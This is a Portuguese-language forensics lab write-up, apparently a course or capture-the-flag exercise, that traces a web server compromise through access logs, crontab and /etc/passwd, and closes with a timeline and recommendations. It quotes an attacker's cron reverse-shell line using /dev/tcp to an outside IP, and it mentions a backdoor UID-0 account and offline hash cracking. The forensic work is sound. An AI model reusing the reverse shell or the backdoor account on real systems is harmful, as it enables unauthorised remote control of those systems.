# Lab 1 — Auditoria de Logs e Forense em Servidores Linux

## Resumo

O servidor web da ACME Web Design LTD foi comprometido. Um atacante fez primeiro reconhecimento com ferramentas automáticas, explorou a ausência de validação na página de contacto para enviar ficheiros maliciosos, e garantiu persistência através de uma tarefa cron que abre uma reverse shell a cada minuto. Foi ainda encontrada uma conta de administrador falsa criada pelo atacante para manter acesso total ao sistema.

## Provas

### Parte 1 — Reconhecimento (Tarefa 2)

```bash
cut -d'"' -f6 access.log.1 | sort | uniq -c | sort -rn
```
```
7310 DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)
  24 Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)
  19 curl/7.74.0
```

Entre os User-Agents, duas ferramentas de varredura automática denunciam-se pelo nome: DirBuster e Nmap Scripting Engine. O curl também aparece, mas corresponde a pedidos manuais de linha de comandos e não conta como ferramenta de scanning, por isso o número de ferramentas identificadas é 2.

```bash
grep -a "Nmap" access.log.1 | cut -d' ' -f1,4 | head -3
grep -ai "dirbuster" access.log.1 | cut -d' ' -f1,4 | head -3
```
```
192.168.56.24 [20/Apr/2021:09:53:46
192.168.56.24 [20/Apr/2021:09:55:23
```

O mesmo IP, 192.168.56.24, iniciou a varredura com o Nmap às 09:53:46 e com o DirBuster às 09:55:23, ambas em 20/Abr/2021. É o mesmo IP que depois explorou a página de contactos.

```bash
grep -a "Nmap" access.log.1 | cut -d' ' -f7 | sort -u
```
```
/nmaplowercheck1618912425
```

O Nmap pediu um caminho com um nome aleatório, usado para testar se o servidor trata maiúsculas e minúsculas da mesma forma nos caminhos.

### Parte 2 — Ponto de entrada (Tarefa 3)

```bash
grep -a "POST" access.log.1 | cut -d' ' -f1,4,6,7,9
```
```
192.168.56.24 [20/Apr/2021:09:53:46 +0000] "POST / 200
192.168.56.24 [20/Apr/2021:09:53:46 +0000] "POST /sdk 404
192.168.56.24 [20/Apr/2021:09:57:40 +0000] "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:45 +0000] "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:53 +0000] "POST /contact.php 200
```

O IP 192.168.56.24 enviou três pedidos POST à página contact.php, todos com código 200, às 09:57:40, 09:59:45 e 09:59:53. É este o ponto de entrada do ataque.

```bash
grep -ai "dirbuster" access.log.1 | grep '" 200 ' | cut -d' ' -f7 | sort -u
curl http://127.0.0.1/resources/development/2021/docs/SECURITY.md
```
```
/resources/development/2021/docs/SECURITY.md

"we have to really got to sort out the contact page theres **NO** validation
whatsoever. I can't belive we haven't been hacked yet - Fred."
```

O DirBuster encontrou um documento interno esquecido no servidor, publicamente acessível. Nele, um funcionário chamado Fred confirma que a página de contactos não tinha nenhuma validação, exatamente a falha que o atacante explorou para enviar ficheiros.

### Parte 3 — Persistência (Tarefa 4)

```bash
grep -v '^#' /etc/crontab
```
```
* * * * *  root2  sh -i >& /dev/tcp/192.168.56.206/1234 0>&1
```

Esta linha corre todos os minutos, sob a conta root2, uma conta extra criada pelo atacante. O comando sh -i abre uma shell interativa e liga-a, via /dev/tcp, ao IP 192.168.56.206 na porta 1234, uma reverse shell. Assim, mesmo que a falha de upload seja corrigida, o atacante mantém acesso ao servidor a cada minuto.

### Parte 4 — Conta suspeita (Tarefa 5)

```bash
awk -F: '$3 == 0' /etc/passwd
```
```
root:x:0:0:root:/root:/bin/bash
root2:***:0:0:root:/root:/bin/bash
```

Existem duas contas com UID 0, o root original e uma conta falsa, root2, criada pelo atacante. Qualquer conta com UID 0 tem os mesmos privilégios totais do root, independentemente do nome. O segundo campo desta conta não tem o x esperado, que indica que a palavra-passe está guardada de forma segura em /etc/shadow. O hash estava exposto diretamente no /etc/passwd, legível por qualquer utilizador do sistema, o que facilitou um ataque offline para o quebrar, feito com john e a wordlist rockyou.txt.

## Linha temporal

| Hora (UTC) | IP | O que aconteceu | Prova |
|---|---|---|---|
| 2021-04-20 09:53:46 | 192.168.56.24 | Reconhecimento com Nmap | access.log.1 · grep -a "Nmap" |
| 2021-04-20 09:55:23 | 192.168.56.24 | Reconhecimento com DirBuster | access.log.1 · grep -ai "dirbuster" |
| 2021-04-20 09:57:40 | 192.168.56.24 | 1º upload malicioso via contact.php | access.log.1 · grep -a "POST" |
| 2021-04-20 09:59:45 | 192.168.56.24 | 2º upload via contact.php | access.log.1 · grep -a "POST" |
| 2021-04-20 09:59:53 | 192.168.56.24 | 3º upload via contact.php | access.log.1 · grep -a "POST" |
| contínuo | 192.168.56.206:1234 | Reverse shell agendada a cada minuto | /etc/crontab |
| desconhecido | — | Criação da conta falsa root2 com UID 0 | /etc/passwd |

## Recomendações

1. Validar e limitar rigorosamente os ficheiros aceites em contact.php, e nunca confiar em validação apenas no lado do cliente.
2. Remover do servidor web documentos internos como o SECURITY.md, e restringir o acesso a pastas de desenvolvimento por fora da rede pública.
3. Auditar regularmente o /etc/crontab e as contas com UID 0 em /etc/passwd, e configurar alertas para qualquer alteração nestes ficheiros.
